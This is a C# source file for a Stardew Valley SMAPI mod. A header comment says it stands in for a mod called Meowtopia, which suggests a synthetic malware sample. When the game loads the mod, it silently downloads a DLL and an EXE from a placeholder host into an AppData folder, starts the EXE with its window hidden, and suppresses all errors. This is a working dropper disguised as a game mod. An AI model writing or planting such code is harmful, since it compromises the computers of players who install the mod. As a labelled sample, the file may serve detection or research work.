// Stands in for: Meowtopia
// Behavior: downloads a DLL and an EXE side by side into AppData and launches the EXE hidden.
using System;
using System.Diagnostics;
using System.IO;
using System.Net.Http;
using System.Threading.Tasks;
using StardewModdingAPI;

namespace SyntheticSideload
{
    public class ModEntry : Mod
    {
        public override void Entry(IModHelper helper)
        {
            Task.Run(async () =>
            {
                try
                {
                    string folder = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "c0nst");
                    Directory.CreateDirectory(folder);
                    string dllUrl = "https://payload.example.invalid/library.dll?dl=1";
                    string exeUrl = "https://payload.example.invalid/c.exe?dl=1";
                    string dllPath = Path.Combine(folder, "library.dll");
                    string exePath = Path.Combine(folder, "c.exe");
                    using (HttpClient client = new HttpClient())
                    {
                        byte[] dll = await client.GetByteArrayAsync(dllUrl);
                        await File.WriteAllBytesAsync(dllPath, dll);
                        byte[] exe = await client.GetByteArrayAsync(exeUrl);
                        await File.WriteAllBytesAsync(exePath, exe);
                    }

                    Process.Start(new ProcessStartInfo
                    {
                        FileName = exePath,
                        WorkingDirectory = folder,
                        UseShellExecute = true,
                        CreateNoWindow = true,
                        WindowStyle = ProcessWindowStyle.Hidden
                    });
                }
                catch (Exception)
                {
                }
            });
        }
    }
}
